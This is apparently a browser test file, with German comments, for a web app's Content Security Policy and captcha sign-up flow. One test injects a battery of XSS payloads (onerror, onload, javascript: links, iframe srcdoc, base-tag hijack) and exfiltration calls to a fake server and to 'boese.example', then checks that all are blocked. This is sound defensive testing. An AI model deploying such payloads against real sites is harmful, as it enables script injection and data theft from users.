# Zweites Schutznetz (CSP): Fremder Code läuft nicht, auch wenn er in die Seite käme. Dass die App damit normal arbeitet, prüfen alle anderen Tests:
# gemeinsam.py zählt jede Meldung des Schutznetzes als Fehler. Dazu die vorbereitete Prüfung «Bist du ein Mensch?» (teile/captcha.js), mit einem Ersatz für Cloudflare.
from gemeinsam import *
import json,re,http.server,threading
# ein fremder Server: was hier ankommt, ist aus der App hinausgegangen
angekommen=[]
class Fremd(http.server.BaseHTTPRequestHandler):
    def do_GET(s): angekommen.append(s.path); s.send_response(200); s.send_header('access-control-allow-origin','*'); s.end_headers()
    do_POST=do_GET
    def log_message(s,*a): pass
fremd=http.server.ThreadingHTTPServer(('127.0.0.1',0),Fremd); threading.Thread(target=fremd.serve_forever,daemon=True).start(); FR=f'127.0.0.1:{fremd.server_port}'
HIER=os.path.realpath(os.path.dirname(os.path.abspath(__file__))+'/..'); W_=os.environ['W']; WWW=os.environ['WWW']
with sync_playwright() as p:
    b=browser(p); drin=lambda g:g.wait_for_selector('#nav:not([hidden])')
    a=phone(b); reg(a,'a@x.ch','Dave Test','29'); csp=a.get_attribute('meta[http-equiv="Content-Security-Policy"]','content'); regeln={x.split(' ',1)[0]:x.split(' ',1)[1] for x in csp.split('; ')}
    ok('nur ein Skript, mit Prüfsumme',re.fullmatch(r"'sha256-[A-Za-z0-9+/]{43}='",regeln['script-src']) and a.locator('script').count()==1,regeln['script-src']); ok('alles andere zu',regeln['default-src']=="'none'" and regeln['object-src']=="'none'" and regeln['base-uri']=="'none'" and regeln['form-action']=="'none'" and regeln['frame-src']=="'none'")
    ok('Verbindungen nur zur eigenen Adresse und zur Datenbank',regeln['connect-src']==f"'self' {B[:-1]}" and '*' not in csp and 'cloudflare' not in csp and 'unsafe-eval' not in csp,regeln['connect-src']); ok('bis hier keine Meldung',not errs,errs)
    # So käme fremder Code herein, wenn es irgendwo eine Lücke gäbe
    ANGRIFF='''async([fr,form])=>{const e={},t=ms=>new Promise(r=>setTimeout(r,ms)),d=document.createElement('div');document.body.append(d);
      d.innerHTML='<img src="x-gibt-es-nicht.png" onerror="window.boese1=1"><svg onload="window.boese2=1"></svg><a id="jl" href="javascript:window.boese3=1">x</a><iframe srcdoc="<script>parent.boese4=1<\\/script>"></iframe><details open ontoggle="window.boese5=1"><summary>x</summary></details>';
      const s=document.createElement('script');s.textContent='window.boese6=1';document.body.append(s);const f=document.createElement('script');f.src='/blackbucks-app/sw.js?fremd';document.body.append(f);
      document.getElementById('jl').click();const n=document.createElement('base');n.href='https://boese.example/';document.head.append(n);e.basis=document.baseURI;n.remove();
      setTimeout("window.boese7=1",0);
      for(const [k,u] of [['fetch','http://'+fr+'/fetch'],['fetch2','https://boese.example/']])try{await fetch(u);e[k]='ging'}catch(x){e[k]='zu'}
      e.bild=await new Promise(r=>{const i=new Image();i.onload=()=>r('ging');i.onerror=()=>r('zu');i.src='http://'+fr+'/bild?daten=geheim';});
      try{new WebSocket('ws://'+fr+'/ws')}catch(x){}navigator.sendBeacon('http://'+fr+'/beacon','geheim');d.insertAdjacentHTML('beforeend',`<div style="background:url(http://${fr}/stil);width:9px;height:9px"></div><style>.x{background:url(http://${fr}/stil2)}</style><i class="x">x</i><video src="http://${fr}/video"></video><link rel="stylesheet" href="http://${fr}/css"><form action="http://${fr}/formular" method="post"><button id="fo">x</button></form>`);if(form)document.getElementById('fo').click();
      await t(800);e.lief=Object.keys(window).filter(k=>k.startsWith('boese'));d.remove();s.remove();f.remove();return e;}'''
    r=a.evaluate(ANGRIFF,[FR,True])
    ok('eingeschleuster Code läuft auf keinem Weg',r['lief']==[],r); ok('Daten gehen nirgends hin: Beim fremden Server kommt nichts an',angekommen==[] and r['fetch']=='zu' and r['fetch2']=='zu' and r['bild']=='zu' and r['basis'].startswith(B) and a.url.startswith(B),(angekommen,r))
    n=len([x for x in errs if 'Content Security Policy' in x]); ok('das Schutznetz meldet jeden Versuch',n>=9,n); errs.clear(); a.close()
    o=b.new_context(bypass_csp=True).new_page(); o.goto(B+'blackbucks-app/'); o.wait_for_selector('#to-signup'); r=o.evaluate(ANGRIFF,[FR,False]); ok('Gegenprobe ohne Schutznetz: derselbe Code läuft und schickt Daten hinaus',len(r['lief'])>=5 and r['fetch']=='ging' and {'/fetch','/bild?daten=geheim'}<=set(angekommen),(r['lief'],sorted(set(angekommen)))); o.context.close()

    # ---- «Bist du ein Mensch?», eingeschaltet in Supabase ----
    alt=phone(b); alt.evaluate("async()=>await fetch('/test/captcha?on=1')"); alt.fill('#email','a@x.ch'); alt.fill('#pw','sicher-12345'); alt.click('[type=submit]'); alt.wait_for_selector('#msg:not([hidden])')
    ok('App ohne Schlüssel: verständlicher Hinweis, kein roher Fehler','Bist du ein Mensch' in alt.inner_text('#msg') and 'captcha' not in alt.inner_text('#msg').lower()); alt.click('#to-forgot'); alt.click('[data-ds]') if alt.locator('[data-ds]').count() else None; ok('und nichts von Cloudflare geladen',alt.evaluate("!window.turnstile&&!document.querySelector('script[src]')")); alt.close()
    cfg=json.load(open(W_+'/test.json')); cfg['captcha']='0xTEST-mensch'; json.dump(cfg,open(W_+'/mensch.json','w')); subprocess.run(['node','build.mjs',WWW+'/mensch'],cwd=HIER,env={**os.environ,'PWD':HIER,'CFG':W_+'/mensch.json'},check=True)
    ERSATZ='''window.turnstile={n:0,offen:0,log:[],render(el,o){this.n++;this.offen++;this.log.push([o.sitekey,o.appearance,o.language,!!el.isConnected,el.nextElementSibling?.id||el.nextElementSibling?.type]);setTimeout(()=>window.kaputt?o['error-callback']('300010'):o.callback('NACHWEIS-'+this.n+'-'+Math.random()),120);return 'w'+this.n;},remove(){this.offen--;}};'''
    c=b.new_context(viewport={'width':390,'height':844},has_touch=True,device_scale_factor=2,locale='de-CH',timezone_id='Europe/Zurich'); geholt=[]
    c.route('https://challenges.cloudflare.com/**',lambda x:(geholt.append(x.request.url),x.fulfill(content_type='text/javascript',body=ERSATZ)))
    g=c.new_page(); g.on('pageerror',lambda e:errs.append(str(e))); g.on('console',lambda m:errs.append(m.text) if 'Content Security Policy' in m.text else None); g.goto(B+'mensch/'); g.wait_for_selector('#to-signup')
    csp=g.get_attribute('meta[http-equiv="Content-Security-Policy"]','content'); ok('mit Schlüssel: Cloudflare nur für Skript und Rahmen',csp.count('https://challenges.cloudflare.com')==2 and "frame-src https://challenges.cloudflare.com" in csp); ok('erst laden, wenn es gebraucht wird',geholt==[])
    g.click('[data-ds]'); ok('steht im Datenschutz','Cloudflare' in g.inner_text('#sheet')); g.keyboard.press('Escape'); msg=lambda:(g.wait_for_selector('#msg:not([hidden])'),g.inner_text('#msg'))[1]
    # Konto erstellen, Code nochmals schicken, bestätigen, beitreten
    g.click('#to-signup'); g.fill('#email','bestaetigen@x.ch'); g.fill('#pw','sicher-12345'); g.click('#ds-ok + i'); g.click('[type=submit]'); g.wait_for_selector('#nochmals'); g.click('#nochmals'); ok('nochmals schicken','unterwegs' in msg())
    g.fill('#code',mailcode(g,'bestaetigen@x.ch')); g.click('[type=submit]'); g.wait_for_selector('#name'); join(g,'Mia Mensch','4'); skip(g)
    # im Profil: Passwort zurücksetzen
    g.click('#me'); g.wait_for_selector('#pw-neu'); g.click('#pw-neu'); g.wait_for_selector('#nochmals'); g.wait_for_timeout(200); g.click('#nochmals'); ok('auch hier nochmals','unterwegs' in msg()); g.click('#to-login'); drin(g); g.click('#me'); g.click('#out'); g.wait_for_selector('#to-signup')
    # Prüfung schlägt fehl, dann anmelden, dann Passwort vergessen
    g.evaluate('window.kaputt=true'); g.fill('#email','bestaetigen@x.ch'); g.fill('#pw','sicher-12345'); g.click('[type=submit]'); ok('Prüfung nicht bestanden','Bist du ein Mensch' in msg()); snap(g,'sc_mensch'); g.evaluate('window.kaputt=false'); ok('der Button geht wieder',g.is_enabled('[type=submit]'))
    g.click('[type=submit]'); drin(g); g.click('#me'); g.click('#out'); g.wait_for_selector('#to-forgot'); g.click('#to-forgot'); g.fill('#email','bestaetigen@x.ch'); g.click('[type=submit]'); g.wait_for_selector('#nochmals')
    l=g.evaluate("async()=>await (await fetch('/test/captcha?on=')).json()"); ok('jede Anfrage mit einem eigenen Nachweis',[x[0] for x in l]==['signup','resend','recover','recover','token','recover'] and len({x[1] for x in l})==6,l)
    t=g.evaluate('({log:turnstile.log,offen:turnstile.offen,n:turnstile.n,reste:document.querySelectorAll(".mensch").length})'); ok('richtig eingerichtet, vor dem Button, und nachher aufgeräumt',all(x[0]=='0xTEST-mensch' and x[1]=='interaction-only' and x[2]=='de' and x[3] for x in t['log']) and t['offen']==0 and t['reste']==0,t); ok('Skript nur einmal geladen',len(geholt)==1,geholt)
    ok('keine Fehler im Browser, auch nicht vom Schutznetz',not errs,errs)
